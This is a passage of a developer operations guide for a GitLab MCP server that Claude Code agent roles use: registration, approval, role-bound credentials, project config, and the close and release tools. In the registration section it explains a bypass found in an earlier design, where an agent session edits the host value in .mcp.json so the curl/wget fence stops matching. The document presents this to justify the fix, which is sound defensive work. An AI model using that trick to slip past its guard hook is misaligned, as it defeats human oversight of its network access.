# mcp-gitlab — Registration, Session Identity, Worktrees

The consumer-facing operational doc for this repository's own GitLab MCP server
(`tooling/mcp-gitlab/`, Issue #248). It answers three questions a project that vendors this server
needs answered before it dispatches a single role against it: how the server gets into a session at
all, how it knows whose credential to use, and what a worktree needs to carry for that to keep
working. The server's own internal contract (tool registry, byte safety, policy-as-data) is documented
in each module's own header comment under `tooling/mcp-gitlab/`, not restated here.

## No port, no daemon, no container

**This is the single most common wrong assumption about MCP, so it is stated first and plainly:**
`tooling/mcp-gitlab/server.cjs` is a plain Node process, speaking line-delimited JSON-RPC 2.0 over its
own stdin/stdout. Claude Code itself spawns that process — directly, as a child — for the lifetime of
one session, exactly the way it would spawn `node`, `git`, or any other command-line tool. There is no
port to open, no background daemon to keep running between sessions, and no container image to build
or pull. Registering the server (below) tells Claude Code the launch command and its environment; it
does not stand up infrastructure.

## Registration

Project-scoped MCP servers are declared in `.mcp.json` at the repository root — a plain JSON file,
tracked normally (it carries no secret: host, numeric project id, role name and the `repo::*` label are
all already-public project facts, the same ones `project_params.md` §1/§2/§7 record). **A consumer never
hand-writes this file.** `bootstrap.sh` itself generates or merges it — one `mcp-gitlab-<role>` server
entry per role, read from the target's own just-vendored `.claude/tooling/mcp-gitlab/policy.cjs`'s
`ROLES` export (never a second, hand-typed role list that could drift from it), each entry launching the
CONSUMER's own vendored supervising wrapper (`.claude/tooling/mcp-gitlab/supervisor.cjs` by default —
`--mcp-server-path` overrides this for a newly created entry only), which in turn launches the real
`server.cjs` sitting next to it — see "Diagnostics" below for why a wrapper sits in front of it as of
Task #498. This is what closes the exact class
of manual-transcription defect #274 found: a hand-copied entry pointed at agent-core's OWN source-tree
path (`tooling/mcp-gitlab/server.cjs`, no `.claude/` prefix) instead of the consumer's vendored one.

**The invocation.** `bootstrap.sh` itself is never vendored into a consumer (it is the vendoring engine,
not a vendored artifact — README.md's "Doing it by hand" note) — run it, from the consumer repository's
own working copy, against a clone of the tag being vendored, the same shape README.md already documents,
with the two `--mcp-*` flags appended:

```sh
git clone --depth 1 --branch "$TAG" https://gitlab.com/kekrop-lab/agent-core/instructions.git /tmp/agent-core
/tmp/agent-core/bootstrap.sh --target . --tag "$TAG" \
  --mcp-host <your-gitlab-host> --mcp-project-id <your-numeric-project-id>
```

(`--mcp-host`/`--mcp-project-id` take no trailing `/api` on the host, matching `project_params.md` §1's
own "GitLab host" row.) Three further flags round out an entry's `env`: `--mcp-repo-label repo::<name>`
(the project's `repo::*` marker; agent identities are `project_params.md` §7), `--mcp-secrets-dir <path>` (only needed to override
the default `.claude/secrets/gitlab`, relative to the launching session's own project root — see "Where
the server reads its PAT from" below), and `--mcp-project-config <path>` (the path to this project's own
machine-readable config file — see "Project config file" below). Unlike the other two, `--mcp-project-config`
is **not optional in what it wires**: since agent-core Task #578, `MCP_GITLAB_PROJECT_CONFIG` is set on
every generated/refreshed entry UNCONDITIONALLY, defaulting to `.claude/mcp-gitlab-config.json` when the
flag is omitted — the flag exists only to point at a different path, never to opt out of wiring the
variable at all. `--mcp-host` and `--mcp-project-id` are
a pair: passing exactly one without the other is a usage error, since a host from one source paired with
a project id from another is precisely the mismatched-coordinate guess this step exists to rule out.

**The flags are optional, not merely convenient.** Once a consumer's own `.claude/project_params.md` §1
already has its "GitLab host" and "Numeric project id" rows filled past their `<...>` placeholder form,
an ordinary re-vendor with NO `--mcp-*` flags at all — a plain `bash bootstrap.sh --target . --tag <tag>`,
or pressing the `/sync-instructions` button, or the `tooling/apply.sh`/`install.sh` wrappers, neither of
which forwards the `--mcp-*` flags — reads those two coordinates straight out of that file and
generates/refreshes `.mcp.json` for free. A row still left as `<...>` counts as absent, exactly like the
file not existing at all: bootstrap.sh never guesses past an unanswered parameter. **When neither the
flags nor a filled `project_params.md` §1 are available — the ordinary state on a genuinely first
vendoring run, since that same run is what seeds `project_params.md` with placeholders in the first
place — this step SKIPS entirely, prints exactly why, and does not fail the run.** Passing the flags is
therefore only needed the first time, before `project_params.md` §1 is filled in, or when generating
`.mcp.json` for a host/project id that deliberately differs from what that file records.

**The sequence is honestly two passes, and that is not a rough edge to smooth over — it is
irreducible.** Generating (or refreshing) `.mcp.json` in the working tree does NOT, by itself, arm
`gitlab-fence.cjs` / `gitlab-secrets-file-fence.cjs`: the arming check deliberately reads `.mcp.json` from
the current branch's **git HEAD** (`git show HEAD:.mcp.json`), never the working-tree copy this step
just wrote. The reason is the same one "Fail-closed host discovery" documents below for the fence's host
check generally, and it is not hypothetical: the pre-rework version of that check read `.mcp.json` from
the working tree, and was empirically shown to be a live bypass — a session could edit
`MCP_GITLAB_HOST` to a decoy value with the `Edit` tool (a call `gitlab-fence.cjs` does not cover at
all, only `Bash` is guarded) and every subsequent `curl`/`wget` to the real host in the same session
stopped matching, with no denial and no trace. Reading git HEAD instead means an uncommitted edit — or an
uncommitted, freshly generated file — has no effect on what the fence trusts; the file has to actually
land in the branch's history, an auditable action, before it can arm anything. Treat this as a rule to
work with, not a defect to route around: the honest sequence is **generate** (the invocation above)
**-> commit `.mcp.json`** **-> re-run `bootstrap.sh`** (or press `/sync-instructions`) so the fence reads
the committed file from git HEAD and arms. A tool or script that "solves" this by pointing the arming
check at the working tree instead reopens exactly the bypass just described.

**An existing `.mcp.json` is MERGED, never clobbered — the same discipline `bootstrap.sh` already applies
to a consumer's `.claude/settings.json`.** Any `mcpServers` entry NOT named `mcp-gitlab-<role>` — a
consumer's own, unrelated MCP server — survives every re-run untouched. For an entry that already exists
under one of these names, only its `env`'s `MCP_GITLAB_HOST`/`MCP_GITLAB_PROJECT_ID`/`MCP_GITLAB_ROLE`/
`MCP_GITLAB_PROJECT_CONFIG` keys (plus `MCP_GITLAB_REPO_LABEL`/`MCP_GITLAB_SECRETS_DIR` when a
`--mcp-repo-label`/`--mcp-secrets-dir` value was actually given on that run) are refreshed to the
coordinates just resolved — `MCP_GITLAB_PROJECT_CONFIG` unconditionally, since agent-core Task #578,
defaulting to `.claude/mcp-gitlab-config.json` when `--mcp-project-config` was not given. Its own
`command`/`args` are read once, at the moment the entry is first created, and never rewritten on any
later run. This is what lets a consumer point a role's entry at a customized launch command and have it
survive indefinitely, and it is also what lets THIS repository's OWN `.mcp.json` (source-tree path, no
`.claude/` prefix — the one case that legitimately differs from an ordinary consumer) survive its own
self-re-vendor unweakened, with no special case anywhere in the script for it.

`bootstrap.sh` writes one entry for every role `.claude/tooling/mcp-gitlab/policy.cjs`'s `ROLES` export
names — all seven, whether or not a given project actually dispatches that role (`workflow_overrides.md`
§11 is a project's own routing choice, read nowhere in this generation step). An entry for a role a
project never dispatches simply sits unused: nothing grants its tools to any session's `tools:`
frontmatter (see "Tool allowlisting per role" below), and no PAT file for it needs to exist. The server
name itself (`mcp-gitlab-<role>`) is what the tool names it exposes are namespaced under — see "Tool
allowlisting per role" below.

## Approval — why a registered server is still `⏸ Pending approval` (#301)

**Registering a server in `.mcp.json` (above) is not the same as Claude Code trusting it.** A
project-scoped MCP server a session has never been told to approve shows as `⏸ Pending approval` and is
never connected to — every `mcp__mcp-gitlab-<role>__*` tool is simply absent, not merely erroring. This
is normally closed by an interactive human dialog the first time a server is used; a **dispatched
sub-session has no way to answer that dialog**, so an unapproved server means the role can do nothing
through its only GitLab channel at all (the mechanics behind it are this section).

**Two separate, independently-required things, established empirically rather than assumed:**

1. **This machine's own one-time workspace-trust decision for the target directory** — no file this
   project owns can seed it. The remedy is ordinary and not agent-core-specific: run `claude`
   interactively in the project directory at least once and accept its trust prompt, **before the first
   dispatched sub-session** ever runs there. A fully automated pipeline that dispatches a role without
   ever once opening an interactive session in that directory will hit this — it is the one gap this
   project's own tooling cannot close, named here rather than left to be rediscovered as "broken
   tokens".
2. **Server pre-approval, once trust already holds.** `bootstrap.sh` closes this half itself: step 6
   (`wire_settings_json()`, alongside its `gitlab-fence.cjs` wiring) writes the explicit
   `mcp-gitlab-<role>` name list into the consumer's own COMMITTED `.claude/settings.json`
   (`enabledMcpjsonServers`), read from the SAME `.claude/tooling/mcp-gitlab/policy.cjs` `ROLES` export
   the `.mcp.json` generation above already uses — never a second, hand-typed role list. It is gated on
   the IDENTICAL condition `gitlab-fence.cjs`'s own wiring uses (a committed `.mcp.json` at git HEAD
   naming a determinable host): `ARMED`/`DISARMED`/`NOT wired`/`ARMING CHECK FAILED`, reported on every
   run exactly like the fence lines above it. An existing, unrelated entry in `enabledMcpjsonServers` is
   never touched — merged, not clobbered, the same discipline as every other write this script makes.

**Why the committed file, not `.claude/settings.local.json`:** both were measured to work identically
once workspace trust holds, and so were both `enabledMcpjsonServers` (explicit) and
`enableAllProjectMcpServers` (blanket) — measured directly (`claude mcp list`, cross-checked with a real `claude -p` tool call), never assumed. The committed,
explicit form is used because it is the only one of the four that reaches a consumer through
`bootstrap.sh` and survives a fresh clone: this project's own doctrine is that nothing widens silently,
and a blanket flag would auto-approve whatever a future `.mcp.json` entry adds, unreviewed.

**A dispatched sub-session (the Task tool) is covered by the outer, top-level session's own approval —
it does not need, and cannot be given, one of its own.** Both gates above are read from the top-level
session's own project directory, never from whatever working directory a dispatch prompt hands the
sub-session; a linked worktree carries no settings/trust state of its own to seed (`field-notes.md` §7
already documents everything else about that gap). Establish trust once, in the project's own top-level
checkout, before the first dispatch — never inside a worktree.

**Measured details behind the two gates** (moved here from `field-notes.md` §11, which is no longer
loaded every session):

* **Workspace trust** is `hasTrustDialogAccepted` on the directory's own entry in the user's global
  `~/.claude.json` project cache. **No committed file can seed it**, and non-interactive `-p` mode does
  NOT auto-grant it (the CLI's help text says the trust dialog is "skipped" there — skipped means silently
  treated as untrusted, not silently accepted). An otherwise-correct `enabledMcpjsonServers` list stayed
  `⏸ Pending approval` until trust was independently true.
* **Server pre-approval** is an `enabledMcpjsonServers` array (explicit, by name) or an
  `enableAllProjectMcpServers: true` flag (blanket). Once trust holds, both keys and both settings files
  (committed `.claude/settings.json`, git-ignored `.claude/settings.local.json`) work identically —
  measured across all four combinations. Before trust, none of the four does anything.
* **The sub-session shares the outer session's connections.** A linked worktree carries no entry of its
  own in `~/.claude.json` and no `settings.local.json` (git-ignored files are never materialized there),
  yet a role dispatched into it reaches the MCP tools once the outer session's project directory is
  trusted and has a server list. Do not copy settings files into a worktree; there is nothing there to
  seed.
* **Where the fix lives:** `bootstrap.sh` writes the pre-approval half (above); the trust half stays one
  interactive step per machine — and `/onboard` checks the connection and names whichever half is
  missing.

## Role resolution — fixed at launch, never a call argument

**The role is fixed at process launch, by the session's own configuration, and by nothing else.**
`tooling/mcp-gitlab/context.cjs` (used by the branch/tag/pipeline/milestone/work-item/status tool
family) and `tooling/mcp-gitlab/tools/lib/gitlab-context.cjs` (used by the report/park/comment family,
via `handler-utils.cjs`'s `withClient()`) are the ONLY two places in the whole tree that ever construct
a GitLab client, and both read `MCP_GITLAB_ROLE` from `process.env` and nothing else — neither function
accepts a role, or any other connection fact, as a parameter at all. Concretely:

* **No default role.** `MCP_GITLAB_ROLE` unset is a fail-stop, not a fallback to some implicit identity.
* **No ambient fallback.** An unset or unrecognized value never falls through to the shared `glab` CLI
  config or to any other credential — it is validated against `policy.cjs`'s own `ROLES` enum
  (`architect`, `coder`, `devops`, `tech-writer`, `reviewer`, `qa`, `runner`) and refused by name when it
  is not a member.
* **A "tools/call" argument naming a role has no effect, structurally, not by convention.** No tool
  module under `tooling/mcp-gitlab/tools/` imports or calls `createClient()` at all any more (#258); every
  one of them reaches GitLab exclusively through one of the two zero-argument resolvers above. A caller
  that includes a `"role"` (or `"host"`/`"projectId"`/`"secretsDir"`) key in a call's arguments object is
  not rejected for it — that key is simply never read by anything on the path from a call to an HTTP
  request. `tests/mcp-gitlab-identity.test.sh` asserts this two ways: a source-level sweep proving
  `createClient()` is referenced nowhere outside those two resolvers, and a live call that smuggles in
  every one of the four fields and still authenticates as the env-declared role.
* **A missing PAT file for the declared role is its own, distinct fail-stop** — `GitlabTokenError` naming
  the exact file path — never a silent fall-through to a different role's credential that happens to sit
  in the same secrets directory. Physical presence of a stronger role's PAT file next to the declared
  role's own (missing) one changes nothing: only the declared role's own filename is ever read.

## Project config file — `MCP_GITLAB_PROJECT_CONFIG` (Task #565, MANDATORY since Task #578)

**Mandatory, no opt-out.** Alongside the connection facts above, a `.mcp.json` server entry carries a
fifth env var, `MCP_GITLAB_PROJECT_CONFIG` — the path to this project's own machine-readable config file,
read and validated by `policy.cjs`'s `loadProjectConfig()` against its own schema tag,
`kekrop-mcp-gitlab-config/1` (`PROJECT_CONFIG_SCHEMA`/`validateProjectConfig`). `tooling/mcp-gitlab/
context.cjs`'s `loadAndCacheProjectConfig()` loads and validates it exactly ONCE per process, called from
`server.cjs`'s own `main()` before the server ever answers a `"tools/call"` — never per call, and never
lazily on a tool's own first use; every later reader gets the same cached, validated value back through
that same module's `getProjectConfig()`, never a fresh re-read.

**agent-core Task #578 reversed Task #565's original doctrine.** That original decision — "absent is
tolerated, never fatal" — was right when it was made: every consumer at the time ran with no config file
at all, and a hard failure would have broken all of them on upgrade to buy nothing. It stopped being right
the moment v2.1.0 gave the config its first real consumers (`#566`'s assignee derivation, `#577`'s
`naming["extra-branches"]`): a consumer that upgrades past that release with no config wired gets a
feature that looks installed and silently does nothing — worse than a server that simply refuses to
start until the config is filled in. The two decisions now in force:

1. **Absent is FATAL, exactly like invalid.** `MCP_GITLAB_PROJECT_CONFIG` unset (or blank), or naming a
   file that does not exist, and `loadAndCacheProjectConfig()` throws — naming the env var, and (for the
   genuinely-unset case) the default path (`.claude/mcp-gitlab-config.json`) a project's own `bootstrap.sh`
   wiring uses. `server.cjs`'s `main()` turns that into the identical one-stderr-line-then-exit-1 startup
   failure `loadTools()`'s own `failStartup` already uses for every other bootstrap precondition. **No
   opt-out, no grace period, no warning-only mode** — the whole point is that a consumer cannot re-vendor
   past this without noticing.
2. **Present-but-invalid is fatal.** A config file that fails `loadProjectConfig`'s own
   `validateProjectConfig` (unreadable, unparsable, or schema-invalid — a required string/number field
   missing or the wrong shape, `roles`/`labels`/`naming`/`barrier`/`workItems` not objects, a malformed
   `naming["extra-branches"]` regex source, or a `barrier.jobs` entry that is not a non-empty, distinct
   job-name string) means someone wrote one and got it wrong: the server fails
   startup the same way, naming the offending field. **A freshly-seeded, still-blank template (every
   field in `<...>` placeholder form) is exactly this case, not the absent one above** — since
   `bootstrap.sh` now wires the env var onto every generated/refreshed entry unconditionally (below), a
   consumer that has not yet filled the seeded template in gets this precise, field-level failure the
   moment the next server starts, rather than staying silently unwired the way it used to.

**What the file actually carries** (`policy.cjs`'s own `validateProjectConfig`): `schema` (must equal the
tag above), `host`/`projectPath`/`defaultBranch` (non-empty strings), `projectId` (a positive integer),
`labels` (an object), `roles` (an object — `role -> {username, patFile}` plus an OPTIONAL `email`, the role's commit email — only the doc-first merge gate reads it, for `roles["tech-writer"]` — the mapping the assignee work
`#566`/`#577` needs), `naming` (an object; its currently-checked keys are the OPTIONAL
`naming["extra-branches"]` array `validateBranchName` already consults, #312, and the OPTIONAL
`naming["pre-release-tag"]` regex-source string `tag_create` consults for release-candidate tags, #721), and `barrier` (an object;
its only currently-checked key is the OPTIONAL `barrier.jobs` array of CI job names, agent-core Task
#624 — declaring one or more here makes `mr_merge` check each named job's own individual status in the
MR's head pipeline before merging, playing an unplayed one and posting an MR thread naming a failed one;
see `tooling/mcp-gitlab/tools/mr-merge.cjs`'s own header for the full mechanics. `mr_merge_checks`
(agent-core Task #630) reads the identical `barrier.jobs` config through the SAME shared evaluator,
`tools/lib/merge-gate.cjs`, but never plays a job or posts a thread — see that tool's own entry above).
`workItems` (an object, agent-core Task #688; OPTIONAL like `naming` and `barrier`) carries two keys:
`usesMilestones` (boolean; `true` makes `work_item_create` refuse an item carrying neither `milestoneId`
nor the explicit `noMilestone: true`, a `follow-up` Task exempt — default `false`) and `completionHeadings`
(a non-empty array of distinct heading strings; default `["Done when", "Oracle"]` — the headings under which
a Task's English body must state its completion condition, enforced by `work_item_create` and by
`work_item_update` when the description changes; an Issue is never checked). The same two tools also
compare `summaryLanguage` with the project's `communication_language` and, for Russian, require a Cyrillic
letter in the summary — see `tooling/mcp-gitlab/tools/lib/work-item-checks.cjs`'s own header for all three
rules. `noModules` (an OPTIONAL boolean, agent-core Task #684 — `true` declares that this project has no
module map, and `label_create` then refuses any `module::*` name, case-insensitively, with no network
call; `false`, `null` or absent means undeclared, so `module::*` is allowed as before). Every one of these blocks is entirely OPTIONAL — absent, `null` or `{}` all mean "declares nothing here" — and nothing
beyond shape is enforced for most of them: this loader is not itself a second copy of the label/identity
vocabulary, only a machine-readable statement of it. Three further optional blocks — `reworkCap`,
`testsAdded` and `closeSteps` (agent-core Task #702) — feed the Task-close tools; they are described under
"Close-time configuration and derivations" below.

**`bootstrap.sh` wires `MCP_GITLAB_PROJECT_CONFIG` UNCONDITIONALLY, on every generated/refreshed entry, no
flag required.** Omitted, `--mcp-project-config` defaults to `.claude/mcp-gitlab-config.json` — the same
path `seed_project_file()` seeds the blank template to — so after a re-vendor the variable ALWAYS points
at the seeded file, whatever state it is in: filled, it loads cleanly; still blank, the "invalid" fail-stop
above fires with the precise placeholder-field message instead of a vaguer "no variable set" one. The flag
still exists, for a non-default path, exactly like `--mcp-repo-label`/`--mcp-secrets-dir` — but omitting it
no longer means "don't wire this at all" the way it used to.

**This repository's own state, honestly, right now:** `.mcp.json` carries `MCP_GITLAB_PROJECT_CONFIG:
".claude/mcp-gitlab-config.json"` on all seven role entries (wired directly in the same MR that reversed
the doctrine — this repository runs its own MCP servers from `tooling/`, the source tree, so it could not
merge this Task without also wiring itself, `AGENTS.md` Part 2 §1). The FILE itself
(`.claude/mcp-gitlab-config.json`) is deliberately git-ignored for now and does **not** travel through
that MR: a newly TRACKED file under `.claude/` would be reported as an orphan vendored file by the
vendored, v2.0.17-pinned `instructions-drift.sh` (the source-side `is_project_owned()` exemption reaches
CI only at the next deliberate self-re-vendor to v2.1.0) — so filling it in and restarting the top-level
session is a **manual, post-merge step**, recorded in the `.gitignore` entry itself (which names this Task
and the exact removal condition: the v2.1.0 self-re-vendor, at which point the file becomes tracked like
it is in any other consumer).

## Close-time configuration and derivations (Task #702)

Closing a Task is carried by the tools, not by a document the Architect reads first. Three optional blocks of
the project config file above feed it; `tools/lib/close-config.cjs` owns their meaning and `policy.cjs`'s
`validateProjectConfig` refuses a malformed one at startup, naming the key. Each block is absent, `null` or
an object with unknown keys (such as `_comment`) tolerated.

| Key | Meaning | Undeclared |
|---|---|---|
| `reworkCap`: `{"review": n, "qa": n}` | The project's rework cap — the number of Coder<->Reviewer / Coder<->QA rounds tolerated before a park. `report_finalize` writes it onto `review.cap` / `qa.cap`; the dispatch tools (`status_transition`, `handoff_accept`, `report_append_dispatch`) refuse a rework round beyond it, counted per (loop, implementer role) with the same value for each role (the loop key, `mergeOnly` for a pure master-merge round and the recorded `overrideCap` way past the cap are in the header of `tooling/mcp-gitlab/tools/lib/rework-cap.cjs` and in `docs/task-report.md`, "`mergeOnly` and `capOverride`"). **This key is the single source of a project's cap**: anything else that needs the cap reads it here. | the vendored default, `3` |
| `testsAdded`: `{"fixed": n}` or `{"pattern": "<regex>", "paths": "<regex>"}` | How `code.tests_added` is derived. `fixed`: always `n` (a project with no discrete test methods declares `0`). `pattern`: the number of lines ADDED by the merge request's diff (the text after the leading `+`; file headers, removed and context lines never count) matching the regex, only in files whose new path matches the optional `paths` regex. | `report_finalize` still requires the caller's number (`code-tests-added-required`) |
| `closeSteps`: `{"afterFinalize": [...], "afterClose": [...]}` | Further close steps the project runs; plain strings (e.g. the exact command), named verbatim in the `nextSteps` of `report_finalize` / `item_close` after the tool's own next step. | none |

**What `report_finalize` derives** — the call needs only `taskIid`, `adoptionEntryText` and `followUpsText`:

* **`mr`**, when omitted: the merge request whose source branch is the branch the report records. Exactly one
  => it, if it is merged (finalize runs after `mr_merge`; a lone closed or opened one is refused as `mr-not-merged`). Several with exactly one merged (a branch reopened after an abandoned MR) => the merged one. Several
  otherwise, or none, or a report that records no branch => refused naming every candidate (`mr-ambiguous` /
  `mr-not-resolvable`) and pointing at the explicit argument. An explicit `mr` — an integer, or `null` for a
  decision-only Task — always wins and is never listed as derived.
* **`review.cap` / `qa.cap`**: `reworkCap` when declared (AUTHORITATIVE over a caller-supplied
  `fields.review.cap` / `fields.qa.cap`, which stays accepted for backward compatibility); else the caller's
  value; else `3`. A role never dispatched keeps a `null` section — no cap is invented.
* **`code.tests_added`**: `testsAdded` when declared (authoritative over a caller's); else the caller's, else the
  named refusal. A `pattern` rule over a diff GitLab sent no body for (`collapsed` / `too_large`) inside the
  counted paths is refused (`tests-added-unmeasurable`), never undercounted.
* The result's `derived` lists each value taken from somewhere other than the caller — `{field, value, from}` —
  so the source of every number is on the record.
* **Order of the close lives in the results.** `report_finalize` returns `nextSteps` naming `item_close`;
  `item_close` returns `nextSteps` naming `sh .claude/tooling/task-cleanup.sh <branch> [<worktree-path>]` (when
  the Task had a branch; with the finished-session assertion naming the branch makes, and "a stop is relayed,
  never forced"), each followed by the project's declared `closeSteps`.
* **The two judgment answers' rules** (what an adoption entry is and when "no adoption entry: <reason>" applies;
  what counts as a follow-up and that an explicit "no follow-ups" is an answer) are the parameter descriptions
  of `adoptionEntryText` / `followUpsText` / `followUps`, and a missing answer's refusal says what to write.

The execution-report schema prose and the data principles behind it are in `docs/task-report.md`.

## Release plan — the release checklist as a tool (Task #705)

`release_plan` (Architect-only, read-only, stateless) replaces the checklist `core/workflow.md` §12 used to
carry as prose. Input: `version` (`X.Y.Z` or `vX.Y.Z`), optional `confirmed` (ids of manual steps the caller
has done) and `explain` (ids whose instruction text to include). Output: every step with `state` (`done` /
`pending` / `manual` / `not-applicable`) and one line of `evidence`, a `summary` count, and the **next action**
as one instruction (`next`, `nextAction`) — the first step that is `pending` or `manual`; the tool never
mutates anything and keeps nothing between calls. A step it cannot verify is `manual`, never guessed `done`;
a GitLab failure while checking one step degrades that step to `manual` with the failure as evidence. The
steps and their instruction texts live in `tooling/mcp-gitlab/tools/lib/release-plan-steps.cjs` (the former
checklist, moved), the host reads in `.../release-plan-checks.cjs`.

| # | Step id | How it is known |
|---|---|---|
| 1 | `milestone-work-complete` | check: milestone `v<X.Y.Z>` exists and none of its items is open |
| 2 | `findings-read` | manual (recurring-findings read; never blocks the cut) |
| 3 | `cut-branch` | check: `chore/release-v<X.Y.Z>` exists (or its release MR is merged / the tag exists) |
| 4 | `docs-actualized` | check where it can: README on the release branch mentions the version; otherwise manual |
| 5 | `merge-gate-settings` | check against the declared `expectedSettings`; with none declared, manual with the live values as evidence |
| 6 | `version-file` | manual (DevOps) |
| 7 | `release-verification` | manual (DevOps reports the proof) |
| 8 | `expensive-tier` | check: the newest pipeline of the release branch (branch pipelines plus the release MR's pipelines) for its head commit is `success`; running / awaiting-action get their own instruction |
| 9 | `adoption-notes` | manual always: the declared `adoptionNotesPath` file's existence is only evidence, the instruction names the `milestone-reconcile-adoption.sh` undercount check, to be confirmed once run |
| 10 | `release-mr-merged` | check: an MR from the release branch into the default branch is merged |
| 11 | `milestone-reconciled` | check: the milestone is closed (`milestone_close` refuses with open items; the reconcile script is the instruction) |
| 12 | `release-notes` | manual (Tech-Writer drafts, Architect reviews) |
| 13 | `tag-and-release` | check: an annotated tag AND its Release object exist (created together by `release_create`) |
| 14 | `publish` | check: the newest pipeline on the tag is `success` |

**State comes only from a step's own check or from `confirmed`.** There is no implication between steps: a manual step
stays `manual` until the caller confirms it, a checked step whose read failed stays `manual`, and nothing is ever
reported `done` because a later step is done (the host orders none of them). **`confirmed`** is the caller's word for
a manual step on that call only (the tool keeps no record; the Architect's run-state file holds what it has done).
The release is reported complete only when no step is `pending` or `manual`.

**A project declares its differences in its own config, not in vendored text** — the optional `releasePlan`
block of the project config file above, validated at server startup (an unknown key, step id or placeholder
fails the server, naming it):

| Key | Meaning |
|---|---|
| `notApplicable`: `{"<step id>": "<reason>"}` | a built-in or added step this project does not run, with the reason (reported `not-applicable`) |
| `steps`: `[{"id", "title", "instruction", "after"` or `"before": "<id>", "check"}]` | an added step; placed at the end without `after`/`before`. `check` is optional: `{"kind":"pipeline-job","job":"<CI job>","ref":"<ref>"}` (the newest pipeline of `ref` — default the release branch — that contains the job; its status must be `success`) or `{"kind":"mr-merged","sourceBranch":"<branch>"}`; without one the step is manual |
| `move`: `[{"id", "after"` or `"before": "<id>"}]` | a reordered step (applied after the inserts) |
| `adoptionNotesPath`: `"adoption/{tag}.md"` | where the adoption notes live (the `adoption-notes` step checks it) |
| `expectedSettings`: `{"mergeMethod", "squashOption", "removeSourceBranchAfterMerge", "onlyAllowMergeIfPipelineSucceeds", "onlyAllowMergeIfAllDiscussionsAreResolved"}` | the five project settings the `merge-gate-settings` step compares to the host |

Strings may use `{version}`, `{tag}`, `{branch}` (the release branch) and `{default}`. This repository's own
block (steps 6-7 not applicable; the rule-hit report, `assemble-cores`, the behavioural pre-release run, the
`revendor-rehearsal` job and the local `contract-check` as preconditions; the re-vendor after the tag; tag
and Release together by construction) is in `.claude/mcp-gitlab-config.json`.

## Where the server reads its PAT from, and what a worktree needs

Each server process reads `<MCP_GITLAB_SECRETS_DIR>/<role>.pat` — by default
`.claude/secrets/gitlab/<role>.pat`, resolved relative to the directory Claude Code launched the
process from (the session's own project root: the main checkout for an interactive session, or the
worktree root for a dispatched sub-session working in one, per `project_params.md` §3's
worktree-isolated concurrency model). This repository's own `.mcp.json` does not override
`MCP_GITLAB_SECRETS_DIR` — the default already resolves correctly in either location, with no
per-worktree path to hand-maintain in a tracked file.

**A linked worktree carries none of the repository's git-ignored files** (`field-notes.md` §7), and
`.claude/secrets/gitlab/` is one of them — so a fresh worktree has no PAT files of its own. **Resolved
(#272): nothing needs to be copied there at all.** When the `cwd`-relative default candidate above has
no file for the declared role, `tooling/mcp-gitlab/gitlab.cjs`'s `readPatFileInternal()` falls back to
the SAME role's PAT under the MAIN checkout's own `.claude/secrets/gitlab/` — found via `git rev-parse
--path-format=absolute --git-common-dir`, run as a plain `child_process` call the server makes itself,
never through the Bash tool `gitlab-fence.cjs` inspects, so this lookup needs no carve-out of its own and
is simply invisible to that hook. `--git-common-dir` names the SAME `.git` directory from the main
checkout and from every worktree linked to it alike (verified empirically), so its parent is always the
main checkout's own root regardless of which one the server process's own `cwd` happens to be — the
worktree-isolation property (a dispatched session's tool allowlist already restricts it to exactly one
`mcp-gitlab-<role>` server, so this fallback still only ever reaches that same role's own file) is
unaffected: this is a second CANDIDATE LOCATION for the identical role's own credential, never a
different one, and never a directory-wide copy that would hand a role every other role's authority. Both
of this family's two zero-argument resolvers reach it: `context.cjs` (branch/tag/pipeline/milestone/
work-item/status tools) already passed `secretsDir` through unset when the env var was absent, so it
already got this fallback for free; `tools/lib/gitlab-context.cjs` (report/park/comment tools) used to
apply its OWN literal default (`.claude/secrets/gitlab`) first, which — being a non-empty string —
`gitlab.cjs` treated as an explicit override and never fell back from. Fixed alongside this Task (#272):
that module now leaves `secretsDir` unset too, so `gitlab.cjs` is the single place either default or
fallback is decided.

The **shell/`git push` path** needs the identical fix for a different reason: `git` is the fence's one
carve-out (below), so a `git push` routed through the read-only credential helper (`field-notes.md` §7)
was never actually blocked by the armed fence — but it still needed a `<pat-file>` argument, and the
prior instruction assumed a worktree-local copy that no longer exists. Each role's own
`core/agents/<role>.md` fail-stop step points at the main checkout's secrets directory, and the push guard's refusal prints how to compute it
(the identical `git rev-parse` call, a `git` command, so
composing the resulting path into the credential-helper's own `-c credential.helper=...` argument is
fence-permitted regardless of what that argument names) — see `field-notes.md` §7 for the mechanics.
`project_params.md` §3 records the current state of both paths; it no longer instructs any `cp`/`mv` of
`.claude/secrets/` into a worktree at all.

## Tool allowlisting per role

Each of the seven `.mcp.json` entries is a **separate** MCP server, so the tools it exposes are
namespaced independently: `mcp__mcp-gitlab-coder__branch_create`, `mcp__mcp-gitlab-architect__mr_merge`,
and so on — never a bare `branch_create` a caller could point at any server. Every `core/agents/<role>.md`
loader's own `tools:` frontmatter grants that role's session the matching server's tools by server-name
prefix (`mcp__mcp-gitlab-<role>`), never a different role's. A session's tool allowlist and its MCP
server's own PAT-file presence are therefore two independent layers pointing at the same role — the
allowlist stops a call from being *offered* at all; the PAT-file fail-stop above stops it from
*authenticating* even if it somehow were.

This registers the credential-custody half of session identity. On its own it does not stop a role from
still reaching GitLab through a raw `glab`/`curl` call instead of the MCP tools it was just granted —
closing that path is the fence below (#259).

## Module loading and restart requirement

`tooling/mcp-gitlab/server.cjs` loads every tool module once at process startup via `require()` and
caches them in memory for the process's lifetime. Every tool call uses that same cached registry; there
is no hot-reload or file watch. **When a re-vendor lands a tool fix — a bug correction, a policy change,
a new refusal — the running server process still has the old, pre-vendor code until the top-level
session is exited and started again.** The sync no longer leaves that silent: `tooling/apply.sh` ends its
output with a "RESTART THE CLAUDE CODE SESSION" notice listing the changed server/hook/`settings.json`/`.mcp.json`
files whenever the sync touched any, and the CI sync job carries the same notice into the bump-MR
description.

## Argument validation — a tool's `inputSchema` is enforced, not just documentation (#304)

Every `tools/call` request's `arguments` are validated against the target tool's own `inputSchema`
**before** its handler ever runs — `tooling/mcp-gitlab/schema-validate.cjs`, wired into
`server.cjs`'s `handleToolsCall`. Before this (#304), a schema's own `additionalProperties: false` was
documentation only: nothing in the server actually checked a call's arguments against it, so a handler
that read its object argument field-by-field silently discarded whatever else the caller sent, and the
caller read that as success. One such gap did not even discard the stray field — it persisted straight
into the tracker (`policy.cjs`'s `validateDependsOnEntry` plus `serializeDependsOn`, which wrote a
depends-on entry's raw JSON, unfiltered, into a Task/Issue description).

**What a violation looks like to a caller.** A schema mismatch — an unrecognized key, a wrong type, a
